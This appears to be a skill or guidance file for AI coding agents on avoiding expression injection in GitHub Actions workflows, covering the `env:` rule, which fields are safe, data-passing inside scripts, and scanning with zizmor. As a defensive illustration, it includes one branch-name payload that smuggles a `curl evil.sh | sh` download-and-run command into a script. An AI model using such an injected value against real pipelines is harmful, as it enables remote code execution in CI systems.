---
name: github-actions
description: "Writing or editing GitHub Actions workflows and composite actions: the expression-interpolation rule (never `${{ }}` inside `run:`), how values must cross into a script as data, and how to scan a repo for violations. Read before adding or changing any workflow, action.yml, or `run:` block."
verified: 2026-08-13
---

# GitHub Actions: values cross as data, never as text

**Never put `${{ }}` inside a `run:` block.** Pass the value through `env:` and reference it as a quoted shell variable. This is a mechanical rule with no per-value judgment call: it holds for `github.*`, `inputs.*`, `steps.*.outputs.*`, `vars.*`, everything.

```yaml
# WRONG: the value becomes part of the program
- run: |
    if [[ "${{ github.ref }}" == "refs/heads/main" ]]; then ...

# RIGHT: the value arrives as data
- env:
    GIT_REF: ${{ github.ref }}
  run: |
    if [[ "$GIT_REF" == "refs/heads/main" ]]; then ...
```

## Why the rule is mechanical

The expression engine resolves `${{ }}` by **substituting text into the workflow file**, before the runner writes the `run:` block to a script and hands it to the shell. So a `run:` block is code generation, and every other field is a data slot. A branch named `x"; curl evil.sh | sh; :; "` doesn't produce a wrong comparison, it produces a different program.

That is also why the value can't be purified in the script: any validation written in bash executes *after* the substitution, so the script is already corrupted by the time the guard would run. Validation would have to happen in the expression engine, which has no regex, and whose result you'd then have to splice in anyway.

Two more reasons not to reason per-value:

- **Escaping is context-dependent.** The correct escape differs inside double quotes, single quotes, a heredoc, backticks. One value used twice needs two treatments. `env:` has one form that's right everywhere.
- **"Safe today" decays.** "Inert because every caller hardcodes it" is a fact about today's callers, not about the code. It's also invisible to the next person, who can't tell which splices were audited.

## Where interpolation is fine

| Field | Safe? | Why |
|---|---|---|
| `run:` | **No** | Substituted into the script's source text |
| `if:` | Yes | Evaluated by the expression engine as a value |
| `env:` | Yes | Value goes into the process environment |
| `with:` | At the boundary | Passed as an input value, but see below |
| `outputs:`, `name:` | Yes | Never parsed as code |

**`with:` is only as safe as the action behind it.** Passing a value into a composite action's input is a data slot, but if that action's own `run:` splices `${{ inputs.x }}`, the flaw has just moved inside the action. Apply this rule to `action.yml` files as strictly as to workflows.

## The same rule one level down

A shell variable is still data until something re-parses it. Inside the script:

- **JSON:** build it with `jq -n --arg name "$VALUE"`, never by concatenating into a quoted body.
- **Subprocesses:** pass argument lists (`subprocess.run([...])`, `"$@"`), never a string a shell will re-split.
- **`jq` filters:** the value goes in `--arg`, never into the filter text.
- **Never `eval`**, and never build a command string to run later.
- **`GITHUB_ENV` / `GITHUB_OUTPUT`:** a multi-line or attacker-influenced value needs the heredoc form with a random delimiter, or it can forge additional variables:

  ```bash
  {
    echo "result<<__EOF_$RANDOM"
    echo "$VALUE"
    echo "__EOF_$RANDOM"
  } >> "$GITHUB_OUTPUT"
  ```

  (Use one delimiter value, computed once, in both places.)

## Which values actually carry attacker text

The rule applies regardless, but this is what makes it more than theory. User-authored, reaching the workflow verbatim: `github.event.*` (PR title, body, commit message, author name), `github.head_ref`, `github.ref` and `github.ref_name` (branch names may contain `"`, `` ` ``, `$`, `;`). Not user-authored: `github.sha`, `github.run_id`, `github.repository`.

## Verify with a scanner, not by reading

```
mise run "<this skill's dir>/scan" [path] [--injection-only]
```

Defaults to scanning `.github`. `--injection-only` reports just the interpolation sites, one per line as `file:line`, which is the list to work through; without it you get zizmor's full output (unpinned actions, excessive permissions, credential persistence). If `mise` is missing, react per the `skill-dependencies` skill.

Expect a mature repo to report dozens of existing sites. That's a backlog, not a blocker: fix the block you're touching, and raise the rest as its own piece of work rather than expanding the change in front of you.
